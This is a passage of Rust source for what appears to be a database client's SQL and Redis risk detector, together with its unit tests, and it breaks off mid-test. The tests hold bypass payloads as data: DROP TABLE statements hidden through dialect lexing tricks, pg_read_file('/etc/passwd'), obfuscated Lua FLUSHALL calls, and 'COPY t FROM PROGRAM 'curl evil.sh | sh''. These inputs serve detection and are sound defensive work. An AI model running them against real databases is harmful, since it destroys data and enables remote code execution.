            r#"((?:(?:[\w$]+|"(?:[^"]|"")*"|`[^`]*`)\s*\.\s*)*)"#,
            r#"([\w$]+|"(?:[^"]|"")*"|`[^`]*`)\s*\("#
        ))
    });
    // 后面能跟括号、但不是函数调用的关键字与类型名
    const KEYWORDS: &[&str] = &[
        "in",
        "exists",
        "values",
        "as",
        "over",
        "filter",
        "within",
        "using",
        "on",
        "and",
        "or",
        "not",
        "select",
        "from",
        "where",
        "join",
        "any",
        "all",
        "some",
        "case",
        "when",
        "then",
        "else",
        "lateral",
        "partition",
        "by",
        "rows",
        "range",
        "between",
        "interval",
        "array",
        "row",
        "distinct",
        "union",
        "intersect",
        "except",
        "group",
        "order",
        "having",
        "limit",
        "offset",
        "is",
        "like",
        "ilike",
        "tablesample",
        "cube",
        "rollup",
        "grouping",
        "sets",
        "with",
        "recursive",
        "table",
        "explain",
        "key",
        "char",
        "varchar",
        "numeric",
        "decimal",
        "float",
        "double",
        "timestamp",
        "time",
        "precision",
    ];
    const SAFE_FUNCTIONS: &[&str] = &[
        // 聚合与窗口
        "count",
        "sum",
        "avg",
        "min",
        "max",
        "array_agg",
        "string_agg",
        "group_concat",
        "json_agg",
        "jsonb_agg",
        "json_object_agg",
        "jsonb_object_agg",
        "bool_and",
        "bool_or",
        "every",
        "stddev",
        "stddev_pop",
        "stddev_samp",
        "variance",
        "var_pop",
        "var_samp",
        "percentile_cont",
        "percentile_disc",
        "mode",
        "row_number",
        "rank",
        "dense_rank",
        "lag",
        "lead",
        "first_value",
        "last_value",
        "nth_value",
        "ntile",
        "cume_dist",
        "percent_rank",
        // 条件与数学
        "coalesce",
        "nullif",
        "greatest",
        "least",
        "ifnull",
        "isnull",
        "nvl",
        "if",
        "iif",
        "abs",
        "ceil",
        "ceiling",
        "floor",
        "round",
        "trunc",
        "truncate",
        "mod",
        "power",
        "pow",
        "sqrt",
        "exp",
        "ln",
        "log",
        "log10",
        "sign",
        "random",
        "rand",
        // 字符串
        "lower",
        "upper",
        "length",
        "char_length",
        "character_length",
        "octet_length",
        "substring",
        "substr",
        "trim",
        "ltrim",
        "rtrim",
        "btrim",
        "concat",
        "concat_ws",
        "left",
        "right",
        "lpad",
        "rpad",
        "position",
        "strpos",
        "instr",
        "locate",
        "split_part",
        "regexp_replace",
        "replace",
        "regexp_matches",
        "regexp_substr",
        "regexp_like",
        "reverse",
        "repeat",
        "initcap",
        "md5",
        "format",
        "quote_ident",
        "quote_literal",
        "hex",
        "unhex",
        "encode",
        "decode",
        "to_hex",
        "ascii",
        "chr",
        "starts_with",
        // 日期时间
        "now",
        "curdate",
        "curtime",
        "to_char",
        "to_date",
        "to_timestamp",
        "to_number",
        "date_trunc",
        "date_part",
        "extract",
        "age",
        "date_format",
        "date_add",
        "date_sub",
        "datediff",
        "timestampdiff",
        "year",
        "month",
        "day",
        "hour",
        "minute",
        "second",
        "dayofweek",
        "unix_timestamp",
        "from_unixtime",
        "strftime",
        "datetime",
        "date",
        "julianday",
        "make_date",
        "make_timestamp",
        "current_timestamp",
        "localtimestamp",
        // 类型与 JSON
        "cast",
        "convert",
        "typeof",
        "pg_typeof",
        "json_extract",
        "json_unquote",
        "json_object",
        "json_array",
        "json_build_object",
        "jsonb_build_object",
        "json_build_array",
        "jsonb_build_array",
        "to_json",
        "to_jsonb",
        "row_to_json",
        "json_array_length",
        "jsonb_array_length",
        "json_array_elements",
        "jsonb_array_elements",
        "json_array_elements_text",
        "jsonb_array_elements_text",
        "json_each",
        "jsonb_each",
        "json_each_text",
        "jsonb_each_text",
        "json_object_keys",
        "jsonb_object_keys",
        "jsonb_typeof",
        "json_typeof",
        "jsonb_path_query",
        "json_valid",
        // 集合与元信息
        "unnest",
        "generate_series",
        "array_length",
        "cardinality",
        "array_to_string",
        "string_to_array",
        "version",
        "pg_size_pretty",
        "pg_total_relation_size",
        "pg_relation_size",
        "pg_table_size",
        "pg_indexes_size",
        "pg_database_size",
        "current_database",
        "current_schema",
        "database",
        "schema",
    ];
    CALL.captures_iter(s).all(|c| {
        let qualifier = c[1]
            .trim()
            .trim_end_matches('.')
            .trim()
            .to_ascii_lowercase();
        let name = &c[2];
        // 加引号的函数名可能是任何函数(PG "set_config"、MySQL `f`),一律不放行
        if name.starts_with('"') || name.starts_with('`') {
            return false;
        }
        // 带前缀时只认 PG 内置函数所在的 pg_catalog;其他 schema 里的同名函数可能是自定义的
        if !qualifier.is_empty() && qualifier != "pg_catalog" {
            return false;
        }
        let name = name.to_ascii_lowercase();
        KEYWORDS.contains(&name.as_str()) || SAFE_FUNCTIONS.contains(&name.as_str())
    })
}

/// Redis 命令的破坏性检测。清库、换库、关停实例、改服务器配置(`CONFIG SET dir` 可写任意文件)、
/// 清函数库 / 脚本缓存、改复制关系和集群拓扑、踢连接这些一律 Danger;EVAL 的脚本里
/// `redis.call` / `pcall` 点名了这些命令也算。`strict`(prod 连接)时,其余可能写入的命令
/// (含 EVAL / EVALSHA / FCALL)也列出,等级 Warning。
pub fn analyze_redis(cmd: &str, strict: bool) -> Vec<RiskFinding> {
    const DANGER: &[&str] = &["FLUSHALL", "FLUSHDB", "SWAPDB", "SHUTDOWN", "DEBUG", "REPLICAOF", "SLAVEOF", "FAILOVER"];
    /// 带这些子命令才危险的
    const DANGER_SUB: &[(&str, &[&str])] = &[
        ("CONFIG", &["SET", "REWRITE", "RESETSTAT"]),
        ("FUNCTION", &["FLUSH", "DELETE", "RESTORE", "LOAD"]),
        ("SCRIPT", &["FLUSH"]),
        ("ACL", &["SETUSER", "DELUSER", "LOAD"]),
        ("MODULE", &["LOAD", "LOADEX", "UNLOAD"]),
    ];
    /// 子命令不在这里的都危险(集群拓扑、踢连接、暂停客户端……子命令多,按只读白名单判)
    const SAFE_SUB: &[(&str, &[&str])] = &[
        (
            "CLUSTER",
            &[
                "INFO", "NODES", "SLOTS", "SHARDS", "MYID", "MYSHARDID", "KEYSLOT", "COUNTKEYSINSLOT",
                "GETKEYSINSLOT", "LINKS", "REPLICAS", "SLAVES", "COUNT-FAILURE-REPORTS", "HELP",
            ],
        ),
        (
            "CLIENT",
            &[
                "LIST", "INFO", "GETNAME", "SETNAME", "SETINFO", "ID", "GETREDIR", "TRACKINGINFO", "REPLY", "CACHING",
                "TRACKING", "NO-EVICT", "NO-TOUCH", "HELP",
            ],
        ),
    ];
    // 脚本里以字符串字面量出现的危险命令名:普通引号、转义引号(命令行里的 \"…\")、Lua 长括号 [[…]];
    // 不要求前面是 `call(`,`redis.call "FLUSHALL"` 不带括号也是合法 Lua。键名 app:config 不是整串,不误报
    static SCRIPT_DANGER: LazyLock<Regex> = LazyLock::new(|| {
        re(r#"(?i)(?:\\?['"]|\[=*\[)\s*(flushall|flushdb|swapdb|shutdown|debug|replicaof|slaveof|failover|config|function|script|acl|cluster|client|module)\s*(?:\\?['"]|\]=*\])"#)
    });
    // 命令名不是字面量(变量、拼接):看不出会执行什么
    static DYNAMIC_CALL: LazyLock<Regex> = LazyLock::new(|| re(r#"(?i)\bp?call\s*\(\s*[^'"\s\\\[]"#));
    // 相邻字面量的拼接 `'FLUSH'..'ALL'`:先拼成一个再认命令名
    static LITERAL_CONCAT: LazyLock<Regex> = LazyLock::new(|| re(r#"\\?['"]\s*\.\.\s*\\?['"]"#));
    // 取到 redis.call / pcall 的地方(含 redis['call']),与紧跟其后的一个完整字面量命令名
    static CALL_REF: LazyLock<Regex> = LazyLock::new(|| re(r#"(?i)\bredis\s*(?:\.\s*|\[\s*\\?['"])p?call\b"#));
    // 把 redis 整个另存(`local r = redis`):之后从别名调用,看不出会执行什么
    static REDIS_ALIAS: LazyLock<Regex> = LazyLock::new(|| re(r"(?i)=\s*redis\s*(?:$|[^\s.\[\w])|=\s*redis\s+\w"));
    static LITERAL_NAME: LazyLock<Regex> = LazyLock::new(|| {
        re(r#"^\s*(?:\(\s*(?:\\?['"][\w.-]*\\?['"]|\[=*\[[\w.-]*\]=*\])\s*[,)]|(?:\\?['"][\w.-]*\\?['"]|\[=*\[[\w.-]*\]=*\]))"#)
    });

    let s = cmd.trim();
    let mut words = s.split_whitespace();
    let Some(first) = words.next() else {
        return vec![];
    };
    let name = first.to_ascii_uppercase();
    let sub = words.next().unwrap_or("").to_ascii_uppercase();
    let finding = |level, kind: String| vec![RiskFinding { sql: s.to_string(), level, kind, object: None }];

    if DANGER.contains(&name.as_str()) {
        return finding(RiskLevel::Danger, name);
    }
    if DANGER_SUB.iter().any(|(n, subs)| *n == name && subs.contains(&sub.as_str()))
        || SAFE_SUB.iter().any(|(n, subs)| *n == name && !subs.contains(&sub.as_str()))
    {
        return finding(RiskLevel::Danger, format!("{name} {sub}").trim_end().to_string());
    }
    if name == "EVAL" {
        let script = LITERAL_CONCAT.replace_all(&s[first.len()..], "");
        let script = script.as_ref();
        if let Some(m) = SCRIPT_DANGER.captures(script) {
            return finding(RiskLevel::Danger, format!("EVAL {}", m[1].to_ascii_uppercase()));
        }
        if DYNAMIC_CALL.is_match(script) || REDIS_ALIAS.is_match(script) || CALL_REF.find_iter(script).any(|m| !LITERAL_NAME.is_match(&script[m.end()..])) {
            return finding(RiskLevel::Warning, "EVAL".into());
        }
    }
    if strict && crate::rds::lua::command_may_write(s) {
        return finding(RiskLevel::Warning, t!("core.risk.prod_statement", kind = name).to_string());
    }
    vec![]
}

#[cfg(test)]
mod statement_count_tests {
    use super::statement_count;

    #[test]
    fn counts_agree_across_dialects_or_none() {
        assert_eq!(statement_count("UPDATE t SET a = 1 WHERE id = 1;"), Some(1));
        assert_eq!(statement_count("DELETE FROM t; DELETE FROM u"), Some(2));
        // 注释里的引号:按 PG / MySQL 规则是三条
        assert_ne!(statement_count("DELETE FROM t WHERE id=1 /* ' */; DROP TABLE x; /* ' */"), Some(1));
        // 反斜杠转义:MySQL 下字符串在 \' 之前结束
        assert_ne!(statement_count(r"UPDATE t SET a='\' WHERE b=';DROP TABLE x;--'"), Some(1));
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    /// 改成集合 / 区间查找之前的逐条比对写法,只作对照。
    fn analyze_positions_naive(doc: &str, strict: bool, fallback_rules: &[Rules]) -> Vec<(usize, RiskFinding)> {
        let mut found: Vec<(usize, RiskFinding)> = Vec::new();
        for rules in ALL_RULES {
            for l in lex(doc, rules) {
                let raw = doc[l.range.clone()].trim();
                if raw.is_empty() {
                    continue;
                }
                let hit = classify(&l.clean).or_else(|| strict.then(|| classify_guarded_write(&l.clean)).flatten());
                if let Some((level, kind, object)) = hit {
                    let f = RiskFinding {
                        sql: raw.to_string(),
                        level,
                        kind,
                        object,
                    };
                    if !found
                        .iter()
                        .any(|(_, g)| g.sql == f.sql && g.kind == f.kind)
                    {
                        found.push((l.range.start, f));
                    }
                }
            }
        }
        // prod:其余不能判定为只读的语句也要确认。只按连接所用数据库的词法切分,
        // 别的词法切出的残片(MySQL 的 \' 、PG 的 $$ 函数体)不当成语句;整段只读就不必逐条看
        if strict && !is_single_read(doc) && !is_read_only(doc) {
            let mut covered: Vec<std::ops::Range<usize>> = found
                .iter()
                .map(|(at, f)| {
                    let from = at + doc[*at..].find(f.sql.as_str()).unwrap_or(0);
                    from..from + f.sql.len()
                })
                .collect();
            for &rules in fallback_rules {
                for l in lex(doc, rules) {
                    let raw = doc[l.range.clone()].trim();
                    let overlaps = covered.iter().any(|r| r.start < l.range.end && l.range.start < r.end);
                    if raw.is_empty() || overlaps {
                        continue;
                    }
                    if let Some((level, kind, object)) = classify_not_read(&l.clean) {
                        covered.push(l.range.clone());
                        found.push((l.range.start, RiskFinding { sql: raw.to_string(), level, kind, object }));
                    }
                }
            }
        }
        // 同一条语句在某种词法规则下已判为危险(如 WHERE 只出现在另一种规则的字符串里),
        // 就不再重复列出它的「带 WHERE」命中
        if strict {
            let guarded = [t!("core.risk.delete_where").to_string(), t!("core.risk.update_where").to_string()];
            let snapshot: Vec<(String, String)> = found.iter().map(|(_, f)| (f.sql.clone(), f.kind.clone())).collect();
            found.retain(|(_, f)| {
                !guarded.contains(&f.kind) || !snapshot.iter().any(|(sql, kind)| *sql == f.sql && !guarded.contains(kind))
            });
        }
        found.sort_by_key(|(start, _)| *start);
        found
    }

    /// 去重与重叠判断的结果必须和逐条比对的写法完全一致(随机拼接各种语句与词法边界写法)。
    #[test]
    fn analyze_positions_matches_naive() {
        const PARTS: &[&str] = &[
            "DELETE FROM a", "DELETE FROM a WHERE id = 1", "UPDATE t SET v = 1", "UPDATE t SET v = 'x' WHERE id = 2",
            "DROP TABLE a", "SELECT 1", "SELECT f(1)", "INSERT INTO t VALUES (1)", "MERGE INTO t USING s ON 1=1", "CALL p()",
            "TRUNCATE a", "BEGIN", "COMMIT", ";", ";", ";\n", ";;", "  ", "\n", "'", "\"", "`", "\\'", "$$", "$f$", "/*", "*/",
            "/*!", "--", "-- ", "#", "[", "]", "' WHERE '", "WHERE id = 3", "中文", "CREATE FUNCTION g() AS",
        ];
        let mut seed = 88172645463325252u64;
        let mut next = |n: usize| {
            seed ^= seed << 13;
            seed ^= seed >> 7;
            seed ^= seed << 17;
            (seed % n as u64) as usize
        };
        for round in 0..400 {
            let mut doc = String::new();
            for _ in 0..next(25) + 1 {
                doc.push_str(PARTS[next(PARTS.len())]);
                doc.push_str(["", " ", "; "][next(3)]);
            }
            for strict in [false, true] {
                for fallback in [&[Rules::Pg, Rules::Sqlite][..], &[Rules::MySql][..]] {
                    assert_eq!(
                        analyze_positions(&doc, strict, fallback),
                        analyze_positions_naive(&doc, strict, fallback),
                        "round {round} strict {strict}: {doc}"
                    );
                }
            }
        }
    }

    /// 修前后耗时对照(手动跑):cargo test -p datum-core --lib analyze_positions_timing -- --ignored --nocapture
    #[test]
    #[ignore]
    fn analyze_positions_timing() {
        for n in [3_000usize, 12_000] {
            let doc: String = (0..n)
                .map(|i| format!("UPDATE t SET name = 'name {i}', v = 'some text value' WHERE id = {i};\n"))
                .collect();
            let fallback = [Rules::Pg, Rules::Sqlite];
            let t = std::time::Instant::now();
            let new = analyze_positions(&doc, true, &fallback);
            let new_time = t.elapsed();
            let t = std::time::Instant::now();
            let old = analyze_positions_naive(&doc, true, &fallback);
            println!("{n} 条:原写法 {:?},现在 {new_time:?}", t.elapsed());
            assert_eq!(new, old);
        }
    }

    #[test]
    fn single_read_allows_quoted_identifiers() {
        assert!(is_single_read(r#"SELECT * FROM "Orders" LIMIT 5"#));
        assert!(is_single_read("SELECT `name` FROM `order` WHERE id = 1;"));
        assert!(is_single_read("SELECT 1"));
        assert!(!is_single_read(r#"SELECT * FROM "a"; DELETE FROM b"#));
        assert!(!is_single_read(r#"SELECT pg_sleep(10), "x" FROM t"#));
        assert!(!is_single_read("SELECT * FROM `t` INTO OUTFILE '/tmp/x'"));
        assert!(!is_single_read(r#"UPDATE "t" SET a = 1"#));
        assert!(!is_single_read("PRAGMA \"main\".foreign_keys = off"));
        assert!(!is_single_read("SELECT 1 # ;\nDELETE FROM t"));
        assert!(!is_single_read(r#"SELECT pg_advisory_lock/**/(1) FROM "t""#));
        assert!(!is_single_read("SELECT set_config -- x\n('search_path', 'x', false), `a` FROM t"));
        assert!(!is_single_read("SELECT /*!GET_LOCK*/('x', 0), `a` FROM t"));
        assert!(!is_single_read(r#"SELECT "pg_read_file"('/etc/passwd')"#));
        assert!(!is_single_read("SELECT `load_file`('/etc/passwd')"));
        assert!(!is_single_read(r#"SELECT pg_catalog."pg_read_file"('x')"#));
        assert!(!is_single_read(r#"SELECT U&"pg\005fsleep"(10)"#));
    }

    #[test]
    fn session_state_statements() {
        for s in ["BEGIN", "begin;", "START TRANSACTION", "COMMIT", "ROLLBACK", "SET ROLE admin", "set search_path = x",
            "RESET ALL", "LOCK TABLE t", "USE other", "/* x */ BEGIN", "-- c\nSAVEPOINT a", "PRAGMA foreign_keys = off",
            "DISCARD ALL", "ATTACH 'x.db' AS x", "END", ";BEGIN", " ; SET search_path = x",
            "SELECT set_config('search_path', 'x', false)", "SELECT pg_advisory_lock/**/(1)", "DO GET_LOCK('x', 0)",
            "SELECT GET_LOCK('x', 0)", "FLUSH TABLES WITH READ LOCK", "SELECT 1 INTO @v", "CREATE TEMP TABLE x (a int)",
            "CREATE TEMPORARY TABLE x (a int)", "CALL p()", "SELECT * INTO TEMP t FROM x", "CREATE TABLE pg_temp.x (a int)",
            "CREATE OR REPLACE TEMP VIEW v AS SELECT 1", "CREATE TABLE temp.x (a)", "UPDATE t SET a = (@v := a + 1)",
            "CREATE TABLE \"pg_temp\".x (a int)", "CREATE TABLE `temp`.x (a)", "CREATE TABLE [temp].x (a)",
            "SELECT * INTO LOCAL TEMP t FROM x", r#"SELECT U&"set\005fconfig"('a', 'b', false)"#,
            r#"CREATE TABLE U&"pg\005ftemp".x (a int)"#, "CREATE TABLE 'temp'.x (a)"] {
            assert!(changes_session_state(s), "{s}");
        }
        for s in ["UPDATE t SET a = 1", "DELETE FROM t", "INSERT INTO t VALUES (1)", "CREATE TABLE t (a int)",
            "DROP TABLE t", "ALTER TABLE t ADD c int", "WITH x AS (SELECT 1) UPDATE t SET a = 1", "UPDATE settings SET v = 1"] {
            assert!(!changes_session_state(s), "{s}");
        }
    }

    fn one(sql: &str) -> RiskFinding {
        let f = analyze_sql(sql);
        assert_eq!(f.len(), 1, "{sql}");
        f.into_iter().next().unwrap()
    }

    #[test]
    fn mysql_schema_changes_are_listed_for_assessment() {
        let f = analyze_sql_mysql(
            "SELECT 1; ALTER TABLE t ADD COLUMN c INT; DELETE FROM t; ALTER TABLE t DROP COLUMN x; CREATE INDEX i ON t (a)",
            false,
        );
        let got: Vec<(&str, bool, bool)> =
            f.iter().map(|m| (m.finding.kind.as_str(), m.schema_change, m.assess_only)).collect();
        let delete = t!("core.risk.delete_no_where").to_string();
        assert_eq!(
            got,
            [
                ("ALTER TABLE", true, true),
                (delete.as_str(), false, false),
                // 本来就算破坏性的 ALTER … DROP:照常列出,同时做评估
                ("ALTER TABLE … DROP", true, false),
                ("CREATE INDEX", true, true),
            ]
        );
        assert_eq!(f[0].finding.object.as_deref(), Some("t"));
        // 其他库的分析不受影响
        assert!(analyze_sql("ALTER TABLE t ADD COLUMN c INT").is_empty());
        assert!(analyze_sql_mysql("UPDATE t SET a = 1 WHERE id = 1", false).is_empty());
        assert_eq!(analyze_sql_mysql("UPDATE t SET a = 1 WHERE id = 1", true).len(), 1);
    }

    #[test]
    fn drop_table_is_danger_with_object() {
        let f = one("DROP TABLE IF EXISTS public.\"Users\"");
        assert_eq!(f.level, RiskLevel::Danger);
        assert_eq!(f.kind, "DROP TABLE");
        assert_eq!(f.object.as_deref(), Some("Users"));
    }

    #[test]
    fn drop_index_is_warning() {
        let f = one("drop index concurrently idx_a");
        assert_eq!(f.level, RiskLevel::Warning);
        assert_eq!(f.object.as_deref(), Some("idx_a"));
    }

    #[test]
    fn delete_and_update_without_where() {
        assert_eq!(
            one("delete from `orders`").object.as_deref(),
            Some("orders")
        );
        assert_eq!(one("UPDATE users SET a = 1").kind, "UPDATE without WHERE");
        assert!(analyze_sql("delete from t where id = 1").is_empty());
    }

    #[test]
    fn where_inside_string_or_comment_does_not_count() {
        assert_eq!(analyze_sql("delete from t -- where id = 1").len(), 1);
        assert_eq!(analyze_sql("update t set note = 'where'").len(), 1);
    }

    #[test]
    fn truncate_and_alter() {
        assert_eq!(one("TRUNCATE TABLE logs").object.as_deref(), Some("logs"));
        let f = one("alter table t drop column c");
        assert_eq!(f.kind, "ALTER TABLE … DROP");
        assert!(analyze_sql("alter table t add column c int").is_empty());
    }

    #[test]
    fn multiple_statements_reported_in_order() {
        let f = analyze_sql("select 1; drop table a; truncate b");
        assert_eq!(
            f.iter().map(|x| x.kind.as_str()).collect::<Vec<_>>(),
            vec!["DROP TABLE", "TRUNCATE"]
        );
    }

    /// 以前能绕过检测的写法
    #[test]
    fn previously_bypassed_forms_are_caught() {
        for sql in [
            "WITH x AS (DELETE FROM t RETURNING *) SELECT * FROM x",
            "# 说明\nDROP TABLE t",
            "/*!50000 DROP TABLE t */",
            "DO $$ BEGIN DELETE FROM t; END $$",
            "CALL purge_all()",
            "EXPLAIN ANALYZE DELETE FROM t WHERE id = 1",
        ] {
            // 不同词法规则可能把同一段切成不同语句,各报一次;至少要报出来
            assert!(!analyze_sql(sql).is_empty(), "{sql}");
        }
        // 普通注释仍被忽略
        assert!(analyze_sql("/* drop table t */ select 1").is_empty());
        // PG 的 # 是运算符:句中的 # 不能把后面的语句藏起来
        assert_eq!(analyze_sql("select 1 # 2; drop table t").len(), 1);
    }

    /// 各数据库词法差异造成的绕过:分析器以为在字符串/注释里,数据库却会执行。
    #[test]
    fn dialect_lexing_differentials_are_caught() {
        for sql in [
            // MySQL:\' 是转义,字符串在 \'' 处结束,后面的 DROP 会执行
            "SELECT 'a\\'' ; DROP TABLE t; -- '",
            // PG:$$…$$ 是字符串,其中的 ' 不开启字符串
            "SELECT $$'$$; DROP TABLE t; --'",
            "SELECT $tag$ ' $tag$; DROP TABLE t; --'",
            // MySQL:# 注释掉了单引号
            "SELECT 1 #'\n; DROP TABLE t; -- '",
            // 块注释里的引号
            "/* ' */; DROP TABLE t; -- '",
            // MySQL:--x 不是注释
            "SELECT 1 --'\n; DROP TABLE t; -- '",
            // PG 的 E'' 支持反斜杠
            "SELECT E'\\''; DROP TABLE t; --'",
            // SQLite 的 [标识符] 里的单引号
            "SELECT [']; DROP TABLE t; --'",
            // MariaDB 的可执行注释
            "/*M!100100 DROP TABLE t */",
            // PG 关闭 standard_conforming_strings 时普通字符串的反斜杠转义,配合 # 运算符
            "SELECT 'a\\'' # '\n; DROP TABLE t; -- '",
        ] {
            assert!(
                analyze_sql(sql).iter().any(|f| f.kind.starts_with("DROP")),
                "未识别: {sql}"
            );
            assert!(!is_read_only(sql), "误判为只读: {sql}");
        }
    }

    /// 合法的引号、注释写法不应误报。
    #[test]
    fn quoting_does_not_cause_false_positives() {
        for sql in [
            "SELECT 'it''s; drop table t' FROM a",
            "SELECT \"drop;table\" FROM a",
            "SELECT `x;drop table t` FROM a",
            "SELECT 1 -- ; drop table t",
            "SELECT /* ; drop table t */ 1",
        ] {
            assert!(analyze_sql(sql).is_empty(), "误报: {sql}");
        }
        assert!(is_read_only("SELECT 'it''s' FROM t; SELECT 2"));
    }

    #[test]
    fn read_only_whitelist() {
        for sql in [
            "SELECT count(*), max(id), lower(name) FROM t WHERE id IN (1, 2) AND EXISTS (SELECT 1)",
            "SELECT date_trunc('day', created_at) d, row_number() OVER (PARTITION BY a ORDER BY b) FROM t",
            "SELECT CAST(x AS varchar(10)), coalesce(a, 0) FROM t",
            "SELECT pg_catalog.lower(name) FROM t",
            "SELECT id, updated_at FROM t WHERE note = 'delete me'",
            "WITH a AS (SELECT 1) SELECT * FROM a",
            "EXPLAIN SELECT 1",
            "SHOW TABLES; DESC t",
            "PRAGMA table_info(t)",
        ] {
            assert!(is_read_only(sql), "{sql}");
        }
        for sql in [
            "",
            // 含方言敏感写法的一律要求确认
            "SELECT 1 -- note",
            "SELECT /* c */ 1",
            "SELECT 'a\\b'",
            "SELECT \"col\" FROM t",
            "SELECT `col` FROM t",
            "SELECT $$x$$",
            "SELECT [col] FROM t",
            "SELECT 1 # note",
            // 有副作用的函数与设置类 PRAGMA
            "SELECT set_config('search_path', 'x', false)",
            "SELECT pg_notify('ch', 'hi')",
            "SELECT my_cleanup_func()",
            "SELECT public.do_stuff(1)",
            "SELECT load_extension('/tmp/x')",
            "SELECT GET_LOCK('a', 10)",
            // 加引号或带 schema 前缀的函数名
            "SELECT \"set_config\"('search_path', 'x', false)",
            "SELECT `get_lock`('a', 10)",
            "SELECT myschema.lower(name) FROM t",
            "SELECT \"public\".\"count\"(1)",
            "SELECT set_config /* c */ ('a', 'b', false)",
            "PRAGMA journal_mode(WAL)",
            "PRAGMA foreign_keys",
            "DELETE FROM t WHERE id = 1",
            "WITH x AS (DELETE FROM t RETURNING *) SELECT * FROM x",
            "SELECT * INTO t2 FROM t",
            "SELECT * FROM t FOR UPDATE",
            "SELECT * FROM t FOR SHARE",
            "SELECT * FROM t WHERE id = 1 FOR KEY SHARE",
            "SELECT 1; UPDATE t SET a = 1 WHERE id = 1",
            "/*!50000 DROP TABLE t */ SELECT 1",
            "SELECT pg_terminate_backend(123)",
            "SELECT nextval('s')",
            "PRAGMA journal_mode = WAL",
            "EXPLAIN ANALYZE DELETE FROM t WHERE id = 1",
            "INSERT INTO t VALUES (1)",
        ] {
            assert!(!is_read_only(sql), "{sql}");
        }
    }

    #[test]
    fn redis_flush() {
        assert_eq!(analyze_redis("flushdb", false)[0].kind, "FLUSHDB");
        assert!(analyze_redis("get flushall", false).is_empty());
        assert!(analyze_redis("get flushall", true).is_empty());
    }

    #[test]
    fn redis_admin_and_scripts() {
        for (cmd, kind) in [
            ("EVAL \"redis.call('FLUSHALL')\" 0", "EVAL FLUSHALL"),
            ("eval \"return redis.pcall('shutdown')\" 0", "EVAL SHUTDOWN"),
            ("eval \"return redis.call \\\"flushdb\\\"\" 0", "EVAL FLUSHDB"),
            ("EVAL \"redis.call('flushall')\" 0", "EVAL FLUSHALL"),
            ("EVAL redis.call([[FLUSHALL]]) 0", "EVAL FLUSHALL"),
            ("EVAL \"redis.call(\\\"SHUTDOWN\\\")\" 0", "EVAL SHUTDOWN"),
            ("CLUSTER SETSLOT 100 NODE abc", "CLUSTER SETSLOT"),
            ("cluster meet 10.0.0.1 6379", "CLUSTER MEET"),
            ("MODULE LOAD /tmp/x.so", "MODULE LOAD"),
            ("SHUTDOWN NOSAVE", "SHUTDOWN"),
            ("config set dir /tmp", "CONFIG SET"),
            ("FUNCTION FLUSH", "FUNCTION FLUSH"),
            ("swapdb 0 1", "SWAPDB"),
            ("CLIENT KILL ID 3", "CLIENT KILL"),
            ("script flush", "SCRIPT FLUSH"),
        ] {
            let f = analyze_redis(cmd, false);
            assert_eq!(f.len(), 1, "{cmd}");
            assert_eq!(f[0].kind, kind, "{cmd}");
            assert_eq!(f[0].level, RiskLevel::Danger, "{cmd}");
        }
        // 命令名用变量传:看不出会做什么,非 prod 也提示
        let f = analyze_redis("EVAL \"return redis.call(ARGV[1])\" 0 flushall", false);
        assert_eq!((f[0].kind.as_str(), f[0].level), ("EVAL", RiskLevel::Warning));
        // 命令名由字面量拼出来:拼好再认,危险的按危险报
        for cmd in ["EVAL return(redis.call('FLUSH'..'ALL')) 0", "EVAL \"redis.call('flu' .. 'sh' .. 'all')\" 0"] {
            let f = analyze_redis(cmd, false);
            assert_eq!((f[0].kind.as_str(), f[0].level), ("EVAL FLUSHALL", RiskLevel::Danger), "{cmd}");
        }
        // 拼了变量、转义写法、函数另存或按下标取:看不出会做什么
        for cmd in [
            "EVAL \"redis.call('FLUSH'..ARGV[1])\" 0 ALL",
            "EVAL \"redis.call('\\\\70LUSHALL')\" 0",
            "EVAL \"local c = redis.call; c(ARGV[1])\" 0 flushall",
            "EVAL \"redis['call'](ARGV[1])\" 0 flushall",
            "EVAL \"local r=redis; r.call('FLUSH'..ARGV[1])\" 0 ALL",
            "EVAL \"local r = redis r.call('FLUSH'..ARGV[1])\" 0 ALL",
        ] {
            let f = analyze_redis(cmd, false);
            assert_eq!((f.len(), f.first().map(|f| f.kind.as_str())), (1, Some("EVAL")), "{cmd}");
        }
        // 只读与查看类不拦
        for cmd in [
            "CONFIG GET dir",
            "CLIENT LIST",
            "CLUSTER NODES",
            "MODULE LIST",
            "EVAL \"return redis.call('GET', KEYS[1])\" 1 app:config",
            "FCALL f 1 user:script",
            "SET a 1",
            "EVAL \"return redis.call('SET', 'recall', 'x'..ARGV[1])\" 0 a",
            "EVAL \"local v = redis.call('GET', KEYS[1]) return v\" 1 redis",
            "EVAL \"redis.call 'PING' return redis.pcall(\\\"INFO\\\")\" 0",
        ] {
            assert!(analyze_redis(cmd, false).is_empty(), "{cmd}");
        }
        // prod:可能写入的都要确认,只读的不拦
        for cmd in ["SET a 1", "DEL k", "EVALSHA abc 0", "EVAL \"return 1\" 0", "XGROUP DESTROY s g"] {
            let f = analyze_redis(cmd, true);
            assert_eq!(f.len(), 1, "{cmd}");
            assert_eq!(f[0].level, RiskLevel::Warning, "{cmd}");
        }
        for cmd in ["GET a", "SCAN 0", "CONFIG GET maxmemory", "INFO", "  "] {
            assert!(analyze_redis(cmd, true).is_empty(), "{cmd}");
        }
    }


    #[test]
    fn strict_mode_also_flags_guarded_writes() {
        assert!(analyze_sql("UPDATE t SET a = 1 WHERE id = 2").is_empty());
        let f = analyze_sql_strict("UPDATE t SET a = 1 WHERE id = 2; DELETE FROM u WHERE x = 1; SELECT 1");
        assert_eq!(f.len(), 2);
        assert!(f.iter().all(|f| f.level == RiskLevel::Warning));
        assert_eq!(f[0].object.as_deref(), Some("t"));
        assert_eq!(f[1].object.as_deref(), Some("u"));
        // 无 WHERE 的仍按危险列出,且不重复
        let f = analyze_sql_strict("DELETE FROM t");
        assert_eq!(f.len(), 1);
        assert_eq!(f[0].level, RiskLevel::Danger);
        // 某种词法下 WHERE 在字符串里(无 WHERE = 危险):只列危险那一条
        let f = analyze_sql_strict(r"DELETE FROM t WHERE a = 'x\' WHERE'");
        assert_eq!(f.len(), 1, "{f:?}");
    }

    #[test]
    fn strict_mode_confirms_everything_not_read_only() {
        for (sql, kind) in [
            ("MERGE INTO t USING s ON t.id = s.id WHEN MATCHED THEN DELETE", "MERGE"),
            ("COPY t FROM PROGRAM 'curl evil.sh | sh'", "COPY"),
            ("COPY t TO '/tmp/x.csv'", "COPY"),
            ("REPLACE INTO t (id, a) VALUES (1, 2)", "REPLACE"),
            ("RENAME TABLE a TO b", "RENAME"),
            ("INSERT INTO t VALUES (1)", "INSERT"),
            ("SELECT pg_terminate_backend(123)", "SELECT"),
